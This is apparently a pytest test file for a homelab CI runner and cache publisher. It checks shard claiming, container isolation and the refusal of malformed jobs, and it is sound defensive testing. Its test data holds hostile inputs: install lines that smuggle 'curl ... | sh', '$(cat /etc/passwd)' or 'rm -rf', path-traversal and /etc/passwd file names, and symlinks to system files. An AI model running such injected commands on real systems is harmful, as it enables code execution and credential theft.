# SPDX-License-Identifier: AGPL-3.0-or-later
"""The runner and the published package cache, against a throwaway repository.

``scripts/homelab/runner`` (``hglab/runner.py``) and ``scripts/homelab/publish-cache``
(``hglab/cachepub.py``) are driven here against the bare repository of
``tests/_homelab_harness.py``, with its real hooks: the runner fetches and pushes with
real git, as the pusher ``runner-1``, so every claim and result goes through the guard.

Docker is a stand-in (:data:`FAKE_DOCKER`): it records how it was called and leaves
what a test container would leave. What a real container does with ``shard-run`` is
not shown here; what the RUNNER hands it, and what the runner makes of its ending, is.
For a worker's job the pipeline run is the harness's stand-in, and the worker is the
real one.

What is pinned:

* the cache travels as a commit: published only from a complete directory of plain
  files, taken into place whole, with the directory before it kept;
* a shard is claimed once, by one runner; a runner that finishes takes the next
  unclaimed shard; a worker's job comes first, and only when the runner is set to
  take them;
* the KIND of a job is its ref's name: a client's job is never given the pipeline
  run, whatever its blob says;
* a test job may name test files and tests of them, and nothing else: anything else
  is refused before Docker is started;
* a test container gets no network, the runner's own image and script, the cache and
  the environment read-only; an environment is prepared once per key, and one
  pusher's is never another's;
* a machine failure is never a test result, and a test failure is never a machine
  failure;
* a worker's job naming a trunk commit that is not in the trunk's history is refused,
  and the worker then runs it itself.
"""
# covers: scripts/homelab/runner
# covers: scripts/homelab/publish-cache
# covers: scripts/homelab/shard-run
# covers: scripts/homelab/hglab/runner.py
# covers: scripts/homelab/hglab/cachepub.py

from __future__ import annotations

import json
import os
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import pytest
import yaml
from _homelab_harness import HOMELAB, REPO_ROOT, Clone, Lab, make_lab
from hglab import cachepub, gitio, runner, worker
from hglab.config import ConfigError

PIPELINE = """steps:
  - name: lint
    commands:
      - pip install ruff -c .ci/constraints.txt
  - name: pytest
    commands:
      - . scripts/ci-step-env
      - pip install --upgrade pip -c .ci/constraints.txt
      - pip install -e packages/core -e "packages/tracker[dev,serve]" -c .ci/constraints.txt
      - |
        pytest tests/
"""
TREE = {".woodpecker/woodpecker.yml": PIPELINE, "pyproject.toml": "[project]\nname='x'\n",
        "packages/core/pyproject.toml": "[project]\nname='core'\n",
        "tests/test_a.py": "def test_a(): pass\n", "tests/test_b.py": "def test_b(): pass\n",
        "packages/core/tests/test_c.py": "def test_c(): pass\n"}

FAKE_DOCKER = r'''#!/usr/bin/env python3
import json, subprocess, sys
from pathlib import Path

here = Path(__file__).resolve().parent
plan_file = here / "docker-plan.json"
plan = json.loads(plan_file.read_text()) if plan_file.exists() else {}
argv = sys.argv[1:]
with (here / "docker.jsonl").open("a") as handle:
    handle.write(json.dumps(argv) + "\n")
if argv[:2] == ["image", "inspect"]:
    name = argv[-1]
    if "RepoDigests" in argv[argv.index("--format") + 1]:
        print(json.dumps(plan.get("digests", {}).get(name, [])))
    else:
        print(plan.get("image_id", "sha256:image-one"))
    sys.exit(0)
if argv[0] == "pull":
    sys.exit(plan.get("pull_exit", 0))
if argv[0] in ("tag", "rm"):
    sys.exit(0)
assert argv[0] == "run", argv
mounts = {}
for index, arg in enumerate(argv):
    if arg == "-v":
        host, inside, *mode = argv[index + 1].split(":")
        mounts[inside] = (Path(host), mode)
mode, out, env = argv[-1], mounts["/out"][0], mounts["/env"][0]
print(f"stand-in docker: {mode}")
if mode == "prepare":
    code = plan.get("prepare_exit", 0)
    if code == 0:
        (env / "python.txt").write_text("Python 3.11.9\n")
    sys.exit(code)
files = (out / "files.txt").read_text().split()
head = subprocess.run(["git", "-C", str(mounts["/work/src"][0]), "rev-parse", "HEAD"],
                      capture_output=True, text=True).stdout.strip()
with (here / "seen.jsonl").open("a") as handle:
    handle.write(json.dumps({"head": head, "files": files,
                             "deselect": (out / "deselect.txt").read_text(),
                             "install": (out / "install.sh").read_text()}) + "\n")
if plan.get("junit", True):
    (out / "junit.xml").write_text("<testsuites>" + " ".join(files) + "</testsuites>\n")
(out / "coverage.db").write_bytes(b"coverage of " + " ".join(files).encode())
print("x" * plan.get("chatter", 0))
sys.exit(plan.get("test_exit", 0))
'''


class Rig:
    """One runner: its settings, its stand-in Docker, and what that Docker saw."""

    def __init__(self, lab: Lab, tmp: Path, name: str = "runner-1", **settings: Any) -> None:
        self.lab, self.dir = lab, tmp / name
        self.dir.mkdir()
        self.docker = self.dir / "docker"
        self.docker.write_text(FAKE_DOCKER)
        self.docker.chmod(0o755)
        self.values: dict[str, Any] = {
            "remote": str(lab.bare), "work_dir": str(self.dir / "work"),
            "cache_dir": str(self.dir / "cache"), "machine": name,
            "docker": str(self.docker), "git_seconds": 60,
            "run_command": [sys.executable, str(lab.stubs / "run.py")], **settings}

    def settings(self, **more: Any) -> runner.Settings:
        return runner.settings_from({**self.values, **more})

    def plan(self, **plan: Any) -> None:
        (self.dir / "docker-plan.json").write_text(json.dumps(plan))

    def _lines(self, name: str) -> list[Any]:
        path = self.dir / name
        return [json.loads(line) for line in path.read_text().splitlines()] if path.exists() else []

    def calls(self, verb: str = "run") -> list[list[str]]:
        return [argv for argv in self._lines("docker.jsonl") if argv[0] == verb]

    def seen(self) -> list[dict[str, Any]]:
        return self._lines("seen.jsonl")

    def once(self, **more: Any) -> str:
        return runner.once(self.settings(**more))


@pytest.fixture
def lab(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Lab:
    made = make_lab(tmp_path, monkeypatch)
    monkeypatch.setenv("HG_PUSHER", "runner-1")     # as the SSH server would for its key
    return made


@pytest.fixture
def agent(lab: Lab) -> Clone:
    return lab.clone("agent-a")


@pytest.fixture
def rig(lab: Lab, tmp_path: Path) -> Rig:
    return Rig(lab, tmp_path)


def _job(clone: Clone, pusher: str, name: str, blob: Any, files: dict[str, str] | None = None,
         *, scratch: bool = True) -> str:
    """Push a job ``refs/jobs/<pusher>/<name>`` holding ``blob``, and with ``scratch``
    the commit it is about; the commit."""
    clone.git("checkout", "--quiet", "-B", f"work-{name}", "origin/dev")
    commit = clone.commit(dict(files if files is not None else TREE), f"work in progress {name}")
    if scratch:
        assert clone.push(f"{commit}:refs/scratch/{pusher}/{name}", pusher=pusher).returncode == 0
    text = blob if isinstance(blob, str) else json.dumps(blob)
    sha = subprocess.run(["git", "-C", str(clone.path), "hash-object", "-w", "--stdin"],
                         input=text, capture_output=True, text=True, check=True).stdout.strip()
    done = clone.push(f"{sha}:refs/jobs/{pusher}/{name}", pusher=pusher)
    assert done.returncode == 0, done.stderr
    return commit


def _result(lab: Lab, job: str, shard: int = 0) -> dict[str, Any]:
    return json.loads(lab.show(f"refs/results/{job}/{shard}:result.json"))


def _cache(tmp: Path, key: str = "key-one") -> Path:
    directory = tmp / f"built-{key}"
    (directory / "wheels").mkdir(parents=True)
    (directory / "bin").mkdir()
    (directory / "KEY").write_text(key + "\n")
    (directory / "wheels" / "a-1.0-py3-none-any.whl").write_bytes(b"\x00wheel a " + key.encode())
    (directory / "bin" / "jq").write_text("#!/bin/sh\necho jq\n")
    (directory / "bin" / "jq").chmod(0o755)
    return directory


# ── the cache as a ref ──────────────────────────────────────────────────────

def test_a_cache_is_published_as_a_commit_and_taken_whole(lab: Lab, tmp_path: Path) -> None:
    built = _cache(tmp_path)
    commit, new = cachepub.publish(lab.bare, built)
    assert new and lab.ref(cachepub.REF) == commit
    assert gitio.git(lab.bare, "rev-list", "--count", commit) == "1", "no history is kept"
    assert cachepub.publish(lab.bare, built) == (commit, False), "the same cache is not new"
    target = tmp_path / "machine" / "cache"
    assert cachepub.take(lab.bare, commit, target) == "key-one"
    assert (target / "wheels" / "a-1.0-py3-none-any.whl").read_bytes() == b"\x00wheel a key-one"
    assert os.access(target / "bin" / "jq", os.X_OK)

    second, new = cachepub.publish(lab.bare, _cache(tmp_path, "key-two"))
    assert new and second != commit
    assert cachepub.take(lab.bare, second, target) == "key-two"
    assert cachepub.key_of(target.with_name("cache.previous")) == "key-one"
    assert not [p for p in target.parent.iterdir() if ".new-" in p.name]


@pytest.mark.parametrize("spoil", ["no-key", "no-wheels", "link", "link-to-dir"])
def test_a_directory_that_is_not_a_whole_cache_is_not_published(
        lab: Lab, tmp_path: Path, spoil: str) -> None:
    built = _cache(tmp_path)
    if spoil == "no-key":
        (built / "KEY").unlink()
    elif spoil == "no-wheels":
        (built / "wheels" / "a-1.0-py3-none-any.whl").unlink()
    elif spoil == "link":
        (built / "wheels" / "b.whl").symlink_to("/etc/passwd")
    else:
        (built / "extra").symlink_to("/etc")
    with pytest.raises(cachepub.CacheError):
        cachepub.publish(lab.bare, built)
    assert lab.ref(cachepub.REF) == ""


def test_a_commit_holding_a_link_is_not_taken(lab: Lab, tmp_path: Path) -> None:
    blob = gitio.store_blob(lab.bare, "/etc")
    key = gitio.store_blob(lab.bare, "k\n")
    tree = gitio.git(lab.bare, "mktree", stdin=f"100644 blob {key}\tKEY\n120000 blob {blob}\tx\n")
    commit = gitio.git(lab.bare, "commit-tree", tree, "-m", "a cache with a link")
    target = tmp_path / "cache"
    with pytest.raises(cachepub.CacheError, match="plain file or directory"):
        cachepub.take(lab.bare, commit, target)
    assert not target.exists()


def test_no_client_can_push_the_cache(lab: Lab, agent: Clone) -> None:
    tip = agent.commit({"KEY": "forged\n"})
    for pusher in ("agent-a", "runner-1", "owner"):
        done = agent.push(f"{tip}:{cachepub.REF}", pusher=pusher)
        assert done.returncode != 0 and "the package cache is published by the worker" in done.stderr


def test_the_publish_script_reads_the_settings(lab: Lab, tmp_path: Path) -> None:
    script = [str(HOMELAB / "publish-cache")]
    none = subprocess.run(script, capture_output=True, text=True, check=False, timeout=60)
    assert none.returncode == 2 and "cache_dir" in none.stderr
    lab.set(cache_dir=str(_cache(tmp_path)))
    done = subprocess.run(script, capture_output=True, text=True, check=False, timeout=60)
    assert done.returncode == 0 and "cache key key-one (published)" in done.stdout, done.stderr
    again = subprocess.run(script, capture_output=True, text=True, check=False, timeout=60)
    assert "(unchanged)" in again.stdout
    bad = subprocess.run([*script, "--dir", str(tmp_path)], capture_output=True, text=True,
                         check=False, timeout=60)
    assert bad.returncode == 1 and "holds no cache" in bad.stderr


def test_a_runner_takes_the_cache_when_its_ref_moves(lab: Lab, rig: Rig,
                                                    tmp_path: Path) -> None:
    assert rig.once() == "nothing to do"
    assert not (rig.dir / "cache").exists(), "nothing published, nothing taken"
    first, _ = cachepub.publish(lab.bare, _cache(tmp_path))
    rig.once()
    assert cachepub.key_of(rig.dir / "cache") == "key-one"
    rig.once()
    assert not (rig.dir / "cache.previous").exists(), "not taken twice: nothing was replaced"
    cachepub.publish(lab.bare, _cache(tmp_path, "key-two"))
    rig.once()
    assert cachepub.key_of(rig.dir / "cache") == "key-two"
    (rig.dir / "cache" / "KEY").unlink()
    rig.once()
    assert cachepub.key_of(rig.dir / "cache") == "key-two", "a cache that went missing is taken again"
    records = list(map(json.loads, (rig.dir / "work" / "runner.jsonl").read_text().splitlines()))
    assert [r["detail"][:17] for r in records if r["state"] == "cache"][:1] == [
        "cache key-one tak"]
    assert first


# ── claiming and running a test job ─────────────────────────────────────────

def test_a_runner_claims_a_shard_runs_it_and_pushes_the_result(lab: Lab, agent: Clone,
                                                               rig: Rig) -> None:
    commit = _job(agent, "agent-a", "j1", {
        "shards": [["tests/test_a.py", "packages/core/tests/test_c.py"], ["tests/test_b.py"]],
        "deselect": ["tests/test_a.py::test_x[1-a]", "tests/test_b.py::test_other"]})
    assert rig.once() == "ran agent-a/j1 shard 0: exit 0"
    result = _result(lab, "agent-a/j1")
    assert result == {"exit": 0, "machine": "runner-1", "machine_failure": "", "shard": 0,
                      "commit": commit, "python": "Python 3.11.9",
                      "seconds": result["seconds"]}
    assert lab.show("refs/results/agent-a/j1/0:junit.xml") == (
        "<testsuites>tests/test_a.py packages/core/tests/test_c.py</testsuites>")
    assert lab.show("refs/results/agent-a/j1/0:coverage.db").startswith("coverage of tests/test_a")
    assert "stand-in docker: prepare" in lab.show("refs/results/agent-a/j1/0:log.txt")
    (seen,) = rig.seen()
    assert seen["head"] == commit and seen["deselect"] == "tests/test_a.py::test_x[1-a]\n"
    assert seen["install"].splitlines() == [
        "pip install --upgrade pip -c .ci/constraints.txt",
        'pip install -e packages/core -e "packages/tracker[dev,serve]" -c .ci/constraints.txt']

    assert rig.once() == "ran agent-a/j1 shard 1: exit 0", "then the shard nobody had taken"
    assert rig.seen()[1]["files"] == ["tests/test_b.py"]
    assert rig.once() == "nothing to do"
    assert sorted(ref for ref in lab.refs() if ref.startswith("refs/claims/")) == [
        "refs/claims/agent-a/j1/0", "refs/claims/agent-a/j1/1"]
    assert not list((rig.dir / "work" / "runs").iterdir()), "no clone is left behind"


def test_a_job_withdrawn_as_it_was_claimed_is_not_run(lab: Lab, agent: Clone, rig: Rig,
                                                      monkeypatch: pytest.MonkeyPatch) -> None:
    """Whoever pushed a job deletes it when it stops waiting for claims, and runs the
    unclaimed shards itself. A runner whose claim landed a moment later must not run
    the shard a second time."""
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]})
    real = runner.claim

    def claim_then_withdrawn(settings: runner.Settings, space: str, name: str, shard: int) -> bool:
        got = real(settings, space, name, shard)
        assert agent.push(":refs/jobs/agent-a/j1", pusher="agent-a").returncode == 0
        return got

    monkeypatch.setattr(runner, "claim", claim_then_withdrawn)
    assert rig.once() == "agent-a/j1 shard 0 was withdrawn: not run"
    assert rig.calls() == [] and "refs/results/agent-a/j1/0" not in lab.refs()
    assert "refs/claims/agent-a/j1/0" in lab.refs()


def test_a_container_is_named_and_removed_whatever_became_of_it(lab: Lab, agent: Clone,
                                                                rig: Rig) -> None:
    """The limit on a run ends the docker client, not the container: left alone it
    would go on using the machine, with the clone mounted."""
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]})
    rig.once()
    names = [argv[argv.index("--name") + 1] for argv in rig.calls()]
    assert len(names) == 2 and len(set(names)) == 2
    assert all(name.startswith("hg-shard-") for name in names)
    assert rig.calls("rm") == [["rm", "--force", name] for name in names]


def test_each_shard_is_claimed_by_exactly_one_runner(lab: Lab, agent: Clone, rig: Rig,
                                                     tmp_path: Path) -> None:
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"], ["tests/test_b.py"]]})
    other = Rig(lab, tmp_path, "runner-2")
    for one in (rig, other):
        runner.ensure_mirror(one.settings())
    assert runner.claim(rig.settings(), "agent-a", "j1", 0) is True
    assert runner.claim(other.settings(), "agent-a", "j1", 0) is False, "the guard: create only"
    assert other.once() == "ran agent-a/j1 shard 1: exit 0"
    assert _result(lab, "agent-a/j1", 1)["machine"] == "runner-2"
    assert rig.once() == "nothing to do" and other.once() == "nothing to do"


def test_what_a_test_container_is_given(lab: Lab, agent: Clone, rig: Rig,
                                        tmp_path: Path) -> None:
    cachepub.publish(lab.bare, _cache(tmp_path))
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]})
    rig.once(image="the-runners/image:1")
    prepare, test = rig.calls()
    for argv in (prepare, test):
        assert argv[:6] == ["run", "--rm", "--name", argv[3], "--network", "none"]
        assert argv[-4:-1] == ["the-runners/image:1", "/bin/bash", "/hg/shard-run"]
        mounts = [argv[i + 1] for i, a in enumerate(argv) if a == "-v"]
        inside = {m.split(":")[1]: m for m in mounts}
        assert set(inside) == {"/work/src", "/hg/shard-run", "/out", "/env", "/ci-cache"}
        assert inside["/hg/shard-run"] == f"{HOMELAB / 'shard-run'}:/hg/shard-run:ro"
        assert inside["/ci-cache"] == f"{rig.dir / 'cache'}:/ci-cache:ro"
        assert not any("docker.sock" in m or ".ssh" in m for m in mounts)
        assert "--privileged" not in argv
    assert prepare[-1] == "prepare" and test[-1] == "test"
    env_of = {argv[-1]: next(m for m in (argv[i + 1] for i, a in enumerate(argv) if a == "-v")
                             if ":/env" in m) for argv in (prepare, test)}
    assert not env_of["prepare"].endswith(":ro") and env_of["test"].endswith(":/env:ro")


def test_an_environment_is_prepared_once_per_key_and_never_shared_between_pushers(
        lab: Lab, agent: Clone, rig: Rig) -> None:
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"], ["tests/test_b.py"]]})
    rig.once()
    rig.once()
    assert [argv[-1] for argv in rig.calls()] == ["prepare", "test", "test"]
    other = lab.clone("agent-b")
    _job(other, "agent-b", "j1", {"shards": [["tests/test_a.py"]]})
    rig.once()
    assert [argv[-1] for argv in rig.calls()][3:] == ["prepare", "test"], (
        "the same commit content from another pusher gets an environment of its own")
    _job(agent, "agent-a", "j2", {"shards": [["tests/test_a.py"]]},
         {**TREE, "packages/core/pyproject.toml": "[project]\nname='core'\nversion='2'\n"})
    rig.once()
    assert [argv[-1] for argv in rig.calls()][5:] == ["prepare", "test"], "what is installed changed"
    _job(agent, "agent-a", "j3", {"shards": [["tests/test_a.py"]]},
         {**TREE, "tests/test_a.py": "def test_a(): assert True\n"})
    rig.once()
    assert [argv[-1] for argv in rig.calls()][7:] == ["test"], "a changed test needs no new one"
    assert len(list((rig.dir / "work" / "envs").iterdir())) == 3


def test_old_environments_are_removed(lab: Lab, agent: Clone, rig: Rig) -> None:
    for number in range(3):
        _job(agent, "agent-a", f"j{number}", {"shards": [["tests/test_a.py"]]},
             {**TREE, "pyproject.toml": f"[project]\nname='x{number}'\n"})
        rig.once(environments=2)
    assert len(list((rig.dir / "work" / "envs").iterdir())) == 2


@pytest.mark.parametrize("blob", [
    {"shards": [["scripts/auto-pr"]]},
    {"shards": [["tests/test_a.py", "tests/../conftest.py"]]},
    {"shards": [["tests/test_a.py", "/etc/passwd"]]},
    {"shards": [["--collect-only"]]},
    {"shards": [["tests/-p.py"]]},
    {"shards": [["tests/test_a.py::test_a"]]},
    {"shards": [["tests/test a.py"]]},
    {"shards": [["conftest.py"]]},
    {"shards": [[]]},
    {"shards": "tests/test_a.py"},
    {"shards": [["tests/test_a.py"]], "deselect": ["tests/test_a.py"]},
    {"shards": [["tests/test_a.py"]], "deselect": ["tests/test_a.py::x\n--rootdir=/"]},
    {"shards": [["tests/test_a.py"]], "deselect": ["scripts/x.py::test"]},
    {"shards": [["tests/test_a.py"]], "deselect": "tests/test_a.py::test_a"},
    {"kind": "merge", "branch": "feat/x", "tip": "0" * 40, "trunk_at": "0" * 40, "shards": 1},
    "not json at all",
    [1, 2, 3],
])
def test_a_job_that_asks_for_anything_but_tests_is_refused_before_docker(
        lab: Lab, agent: Clone, rig: Rig, blob: Any) -> None:
    _job(agent, "agent-a", "j1", blob)
    said = rig.once(worker_jobs=True)
    assert said.startswith("ran agent-a/j1 shard 0: refused: "), said
    result = _result(lab, "agent-a/j1")
    assert result["machine_failure"].startswith("refused: ") and result["exit"] == 1
    assert rig.calls() == [], "Docker was never started"
    assert lab.runs() == [], "and a client's job is never given the pipeline run"


def test_a_clients_job_dressed_as_the_workers_is_never_given_the_pipeline_run(
        lab: Lab, agent: Clone, rig: Rig) -> None:
    """Everything about it is what the worker would write: a real branch, its tip, the
    trunk's commit, a number for a name. It is under the client's own name, and that
    name is all that decides."""
    tip = agent.work("feat/x", {"src/app.py": "print('changed')\n"})
    _job(agent, "agent-a", "7", {"kind": "merge", "branch": "feat/x", "tip": tip,
                                 "trunk": "dev", "trunk_at": lab.dev(), "shards": 1})
    said = rig.once(worker_jobs=True)
    assert said.startswith("ran agent-a/7 shard 0: refused: a test job names test files"), said
    assert lab.runs() == [] and rig.calls() == []


@pytest.mark.parametrize(("plan", "reason"), [
    ({"prepare_exit": 97}, "the package cache on this machine does not match the commit's pins"),
    ({"prepare_exit": 98}, "this machine has no package cache"),
    ({"prepare_exit": 1}, "preparing the environment ended 1"),
    ({"test_exit": 2}, "the test run ended 2, which is not a verdict on the tests"),
    ({"test_exit": 5}, "the test run ended 5, which is not a verdict on the tests"),
    ({"test_exit": 137}, "the test run ended 137, which is not a verdict on the tests"),
    ({"junit": False}, "the test run left no report"),
])
def test_what_this_machine_could_not_do_is_never_a_test_result(
        lab: Lab, agent: Clone, rig: Rig, plan: dict[str, Any], reason: str) -> None:
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]})
    rig.plan(**plan)
    assert rig.once() == f"ran agent-a/j1 shard 0: {reason}"
    assert _result(lab, "agent-a/j1")["machine_failure"] == reason
    assert "junit.xml" not in gitio.git(lab.bare, "ls-tree", "--name-only",
                                        "refs/results/agent-a/j1/0")
    if "prepare_exit" in plan:
        assert not list((rig.dir / "work" / "envs").iterdir()), "no half-made environment"


def test_other_things_this_machine_cannot_do(lab: Lab, agent: Clone, rig: Rig) -> None:
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]}, scratch=False)
    assert "refs/scratch/agent-a/j1 could not be fetched" in rig.once()
    _job(agent, "agent-a", "j2", {"shards": [["tests/test_a.py"]]},
         {**TREE, ".woodpecker/woodpecker.yml": "steps:\n  - name: pytest\n    commands:\n      - echo hi\n"})
    assert "no pytest step with install lines" in rig.once()
    _job(agent, "agent-a", "j3", {"shards": [["tests/test_a.py"]]})
    assert "preparing the environment ended 125" in rig.once(docker=str(rig.dir / "no-such-docker"))
    assert all(_result(lab, f"agent-a/j{n}")["machine_failure"] for n in (1, 2, 3))


def test_a_test_failure_is_a_result_and_not_this_machines_failure(lab: Lab, agent: Clone,
                                                                  rig: Rig) -> None:
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]})
    rig.plan(test_exit=1, chatter=3 * 1024 * 1024)
    assert rig.once() == "ran agent-a/j1 shard 0: exit 1"
    result = _result(lab, "agent-a/j1")
    assert result["exit"] == 1 and result["machine_failure"] == ""
    assert lab.show("refs/results/agent-a/j1/0:junit.xml").startswith("<testsuites>")
    size = int(gitio.git(lab.bare, "cat-file", "-s", "refs/results/agent-a/j1/0:log.txt"))
    assert size <= runner.LOG_BYTES, "the end of a long log, not all of it"


# ── the install lines ───────────────────────────────────────────────────────

def test_the_install_lines_are_the_pytest_steps_own() -> None:
    """Read as text on a machine with no YAML reader; held here to what one finds in
    the repository's own pipeline file."""
    text = (REPO_ROOT / ".woodpecker" / "woodpecker.yml").read_text()
    (step,) = [s for s in yaml.safe_load(text)["steps"] if s["name"] == "pytest"]
    wanted = [line.strip() for command in step["commands"] for line in str(command).splitlines()
              if line.strip().startswith("pip install ")]
    assert len(wanted) >= 3
    assert runner.install_lines(text) == wanted


@pytest.mark.parametrize("line", [
    "pip install x; curl http://example.invalid | sh",
    "pip install $(cat /etc/passwd)",
    "pip install x && rm -rf /out",
    "pip install `id`",
    "pip install x > /env/READY",
    "pip install x>=1",
    "pip install x < /out/files.txt",
    "pip install x\\",
    "pip install 'x'",
])
def test_an_install_line_that_is_more_than_an_install_is_not_run(line: str) -> None:
    text = f"steps:\n  - name: pytest\n    commands:\n      - {line}\n"
    with pytest.raises(runner.MachineFailure, match="will not run"):
        runner.install_lines(text)


def test_install_lines_of_other_steps_are_not_taken() -> None:
    assert runner.install_lines(PIPELINE) == [
        "pip install --upgrade pip -c .ci/constraints.txt",
        'pip install -e packages/core -e "packages/tracker[dev,serve]" -c .ci/constraints.txt']
    with pytest.raises(runner.MachineFailure, match="no pytest step"):
        runner.install_lines("steps:\n  - name: lint\n    commands:\n      - pip install ruff\n")


# ── the worker's jobs ───────────────────────────────────────────────────────

class Waits:
    """Stands in for ``time.sleep`` while the worker waits on runners: on its first
    wait, a runner looks at the repository."""

    def __init__(self, monkeypatch: pytest.MonkeyPatch, act: Any) -> None:
        self.calls, self.act, self.said, self._sleep = 0, act, "", time.sleep
        monkeypatch.setattr(worker.time, "sleep", self)

    def __call__(self, seconds: float) -> None:
        self.calls += 1
        if self.calls == 1:
            self.said = self.act()
        self._sleep(min(seconds, 0.02))


def test_a_runner_set_to_take_them_runs_the_workers_job_and_the_worker_merges_on_it(
        lab: Lab, agent: Clone, rig: Rig, monkeypatch: pytest.MonkeyPatch) -> None:
    lab.set(claim_wait_seconds=5, result_wait_seconds=30)
    lab.plan(outcomes={"audit": "skipped: no network"})
    tip = agent.work("feat/x", {"src/app.py": "print('changed')\n"})
    waits = Waits(monkeypatch, lambda: rig.once(worker_jobs=True, network_check=["false"]))
    assert lab.states() == ["merged"]
    assert waits.said == "ran worker/1 shard 0: exit 0"
    assert lab.dev() == tip
    (run,) = lab.runs()
    assert run["machine"] == "runner-1" and run["head"] == tip
    assert "HG_CI_NETWORK=none" in run["argv"], "the runner's own network check told the run"
    note = lab.note(tip)
    assert note is not None and note["machine"] == "runner-1"
    assert not list((rig.dir / "work" / "runs").glob("*/src")), "the runner's clone is gone"


def test_a_runner_not_set_to_take_them_leaves_the_workers_jobs(
        lab: Lab, agent: Clone, rig: Rig, monkeypatch: pytest.MonkeyPatch) -> None:
    lab.set(claim_wait_seconds=0.3, result_wait_seconds=5)
    tip = agent.work("feat/x", {"src/app.py": "print('changed')\n"})
    waits = Waits(monkeypatch, rig.once)
    assert lab.states() == ["merged"]
    assert waits.said == "nothing to do"
    assert lab.dev() == tip and lab.runs()[0]["machine"] == "lab-machine", "the worker ran it"


def test_the_workers_job_comes_before_a_clients(lab: Lab, agent: Clone, rig: Rig,
                                                monkeypatch: pytest.MonkeyPatch) -> None:
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]})
    lab.set(claim_wait_seconds=5, result_wait_seconds=30)
    agent.work("feat/x", {"src/app.py": "print('changed')\n"})
    waits = Waits(monkeypatch, lambda: rig.once(worker_jobs=True))
    assert lab.states() == ["merged"]
    assert waits.said == "ran worker/1 shard 0: exit 0"
    assert rig.once(worker_jobs=True) == "ran agent-a/j1 shard 0: exit 0"


def test_a_workers_job_naming_a_trunk_commit_outside_the_trunks_history_is_refused(
        lab: Lab, agent: Clone, rig: Rig) -> None:
    """Only the worker can write such a job, so this is a worker gone wrong or a trunk
    rewound under it. Either way the runner does not run what it cannot place."""
    tip = agent.work("feat/x", {"src/app.py": "print('changed')\n"})
    stray = agent.commit({"stray.txt": "not on dev\n"})
    assert agent.push("HEAD:refs/heads/feat/stray").returncode == 0
    blob = gitio.store_blob(lab.bare, json.dumps({
        "kind": "merge", "branch": "feat/x", "tip": tip, "trunk": "dev", "trunk_at": stray,
        "shards": 1}))
    gitio.git(lab.bare, "update-ref", "refs/jobs/worker/7", blob)
    said = rig.once(worker_jobs=True)
    assert "refused: the trunk commit the job names" in said and "is not in the history" in said
    result = json.loads(lab.show("refs/results/worker/7/0:result.json"))
    assert result["machine_failure"].startswith("refused: ") and result["tip"] == tip
    assert lab.runs() == [], "nothing was run"


@pytest.mark.parametrize("field", ["branch", "tip", "trunk_at"])
def test_a_workers_job_that_does_not_say_what_to_run_is_refused(lab: Lab, agent: Clone,
                                                               rig: Rig, field: str) -> None:
    tip = agent.work("feat/x", {"src/app.py": "print('changed')\n"})
    job = {"kind": "merge", "branch": "feat/x", "tip": tip, "trunk": "dev",
           "trunk_at": lab.dev(), "shards": 1, field: "not a name"}
    gitio.git(lab.bare, "update-ref", "refs/jobs/worker/3",
              gitio.store_blob(lab.bare, json.dumps(job)))
    assert "refused: the job does not name" in rig.once(worker_jobs=True)
    assert lab.runs() == []


# ── the rest ────────────────────────────────────────────────────────────────

def test_a_repository_that_does_not_answer_is_nothing_to_do(lab: Lab, rig: Rig,
                                                            tmp_path: Path) -> None:
    assert rig.once(remote=str(tmp_path / "no-such-repo.git")) == "the repository did not answer"


def test_the_pinned_images_are_held_to_their_digests(lab: Lab, rig: Rig) -> None:
    pins = {"python:3.11-bookworm": "sha256:aaa", "woodpeckerci/plugin-git:2": "sha256:bbb"}
    rig.plan(digests={"python:3.11-bookworm": ["python@sha256:aaa"],
                      "woodpeckerci/plugin-git:2": ["woodpeckerci/plugin-git@sha256:old"]})
    assert runner.sync_images(rig.settings(images=pins)) == ["woodpeckerci/plugin-git:2"]
    assert rig.calls("pull") == [["pull", "--quiet", "woodpeckerci/plugin-git@sha256:bbb"]]
    assert rig.calls("tag") == [["tag", "woodpeckerci/plugin-git@sha256:bbb",
                                 "woodpeckerci/plugin-git:2"]]
    rig.plan(digests={}, pull_exit=1)
    assert runner.sync_images(rig.settings(images=pins)) == [], "no registry, no change"
    assert len(rig.calls("tag")) == 1


def test_the_settings_are_checked() -> None:
    with pytest.raises(ConfigError, match="unknown setting: privileged"):
        runner.settings_from({"remote": "r", "work_dir": "/w", "privileged": True})
    with pytest.raises(ConfigError, match="missing setting: remote"):
        runner.settings_from({"work_dir": "/w"})
    settings = runner.settings_from({"remote": "r", "work_dir": "/w"})
    assert settings.worker_jobs is False and settings.image == "python:3.11-bookworm"


def test_the_runner_script_looks_once_and_there_is_one_per_machine(
        lab: Lab, agent: Clone, rig: Rig, tmp_path: Path) -> None:
    import fcntl
    _job(agent, "agent-a", "j1", {"shards": [["tests/test_a.py"]]})
    config = tmp_path / "runner.json"
    config.write_text(json.dumps(rig.values))
    env = {**os.environ, "HG_RUNNER_CONFIG": str(config)}
    script = [str(HOMELAB / "runner"), "--once"]
    done = subprocess.run(script, env=env, capture_output=True, text=True, check=False, timeout=120)
    assert done.returncode == 0 and "runner: ran agent-a/j1 shard 0: exit 0" in done.stdout, done.stderr
    with (rig.dir / "work" / "runner.lock").open("w") as lock:
        fcntl.flock(lock, fcntl.LOCK_EX)
        held = subprocess.run(script, env=env, capture_output=True, text=True, check=False,
                              timeout=120)
    assert held.returncode == 1 and "a machine has one" in held.stderr
    missing = subprocess.run(script, env={**env, "HG_RUNNER_CONFIG": str(tmp_path / "none.json")},
                             capture_output=True, text=True, check=False, timeout=120)
    assert missing.returncode == 1 and "none.json" in missing.stderr


def test_the_shard_script_is_a_script_that_names_its_two_uses() -> None:
    script = HOMELAB / "shard-run"
    assert os.access(script, os.X_OK)
    assert subprocess.run(["bash", "-n", str(script)], check=False).returncode == 0
    text = script.read_text()
    assert "--network" not in text, "the network is the runner's to give, and it gives none"
    for needed in ("prepare)", "test)", "exit 97", "exit 98", "/out/install.sh",
